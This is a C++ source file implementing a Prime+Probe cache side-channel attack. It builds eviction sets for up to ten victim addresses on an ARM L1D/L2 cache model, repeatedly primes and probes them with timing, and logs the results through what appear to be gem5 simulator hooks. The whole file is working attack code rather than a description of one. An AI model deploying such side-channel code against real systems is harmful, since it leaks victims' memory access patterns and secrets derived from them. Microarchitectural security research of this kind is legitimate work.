
extern "C"{
    #include "ppc/pp.h"
}
#include <vector>
#include <array>
#include "stdio.h"
#include "m5_tools.h"
#define RES_SIZE 2000000 //800000
#define ABNORMAL 30000



extern volatile bool USR_READY;
extern volatile bool USR_FINISH;

PpPrime_t *p0=NULL,*p1=NULL,*p2=NULL,*p3=NULL,
    *p4=NULL,*p5=NULL,*p6=NULL,*p7=NULL,*p8=NULL,*p9=NULL;
size_t victim_count=0;
PpTask_t* ta;
PpCacheDescr_t* caches;
std::vector<uint32_t> silent_set;
PpResult_t* res;
std::array<PpResult_t,RES_SIZE> res_array;

//PpPrime_set_prop(P(i),PPPRIME_REVERSE_DIR)
#define P(i) p##i
#define PRIME_INIT(i) case i:P(i)=PpTask_new_prime(ta,victim_list[i],16);;break;
#define PRIME_PRIME(i)  if(P(i)!=NULL)P(i)=PpPrime_prime(P(i));
#define PRIME_PROBE(i,res_it)  P(i)=PpResult_probe_and_extract(res_it,P(i),ABNORMAL);
#define PRIME_PROBE_case(i,res_it) case i:PRIME_PROBE(i,res_it);break;

bool cache_quiet_result=false;

void init_attack(std::vector<size_t> victim_list){
    caches=PpCacheDescr_ARMinit(PP_L1D,32*PP_1KB,4,NULL);
  PpCacheDescr_ARMinit(PP_L2,PP_1MB,16,caches);
  PpCacheDescr_dbg(caches);
  ta=PpTask_create(caches);
  //PpTask_dbg(ta);
  PpTask_allocate(ta,PP_FALSE);
  //PpTask_dbg(ta);
  victim_count=victim_list.size();
  for(size_t i=0;i<victim_list.size();i++){
    printf("victim:%lx index=%lx\n",
        victim_list[i],
        PpCacheDescr_index(ta->llc,victim_list[i]));
    silent_set.push_back(PpCacheDescr_index(ta->llc,victim_list[i]));
    switch (i)
    {
    PRIME_INIT(0)
    PRIME_INIT(1)
    PRIME_INIT(2)
    PRIME_INIT(3)
    PRIME_INIT(4)
    PRIME_INIT(5)
    PRIME_INIT(6)
    PRIME_INIT(7)
    PRIME_INIT(8)
    PRIME_INIT(9)
    default:
      break;
    }
  }
  //noisy set are 0,1,2,3
  //if(cache_quiet_result){
  //  res=PpResult_table_init(RES_SIZE,silent_set.data(),silent_set.size(),PP_TRUE,ta);
  //  printf("attack inited. res[%li]\n",RES_SIZE);
  //}
}

void attack_wait_loop(){
    printf("attack inited. waiting for signal while refreshing TLB, res[%li]\n",RES_SIZE);
    size_t i=0;
    while(!USR_READY){
        res_array[i].victim_addr=0xdeadbead;
        i+=2000;
        if(i>=res_array.size())i=0;
    }
  }
size_t last_i=0;
void attack_loop(){
    arm_v8_timing_init();
    register size_t reg_victim_count=victim_count;
    register bool reg_cache_quiet_result=cache_quiet_result;
    register PpResult_t* res_it;
    if(reg_cache_quiet_result)
        res_it=res;
    else
        res_it=&res_array[0];
    PRIME_PRIME(0)
    PRIME_PRIME(1)
    PRIME_PRIME(2)
    PRIME_PRIME(3)
    PRIME_PRIME(4)
    PRIME_PRIME(5)
    PRIME_PRIME(6)
    PRIME_PRIME(7)
    PRIME_PRIME(8)
    PRIME_PRIME(9)
    register size_t i=0;
    //main loop
    while(i<RES_SIZE){
              asm volatile("attack_core_loop:");
          switch (i%reg_victim_count)
          {
          PRIME_PROBE_case(0,res_it);
          PRIME_PROBE_case(1,res_it);
          PRIME_PROBE_case(2,res_it);
          PRIME_PROBE_case(3,res_it);
          PRIME_PROBE_case(4,res_it);
          PRIME_PROBE_case(5,res_it);
          PRIME_PROBE_case(6,res_it);
          PRIME_PROBE_case(7,res_it);
          PRIME_PROBE_case(8,res_it);
          PRIME_PROBE_case(9,res_it);
          default:
              break;
          }
          i++;
          if(reg_cache_quiet_result)
              res_it=res_it->next;
          else
              res_it=&res_array[i];
          if(USR_FINISH)break;
        }
  asm volatile("attack_core_end:");
  last_i=i;
}

void output_function(){
    printf("output:%li\n",last_i);
    PpResult_t* res_it;
    if(cache_quiet_result)
        res_it=res;
    else
        res_it=&res_array[0];
    size_t i=0;
    size_t curr_offset=0;
    char buffer[255];
    while(i<last_i){
        size_t len=PpResult_to_string( res_it,i,buffer,255);
        m5_write_file(buffer,len,curr_offset,"output.log");
        curr_offset+=len;
        i++;

        if(cache_quiet_result)
            res_it=res_it->next;
        else{
            res_it=&res_array[i];
        }
        if(i%1000==0){
            printf("batch:%li\n",i);
        }
  }
  m5_exit(0);
}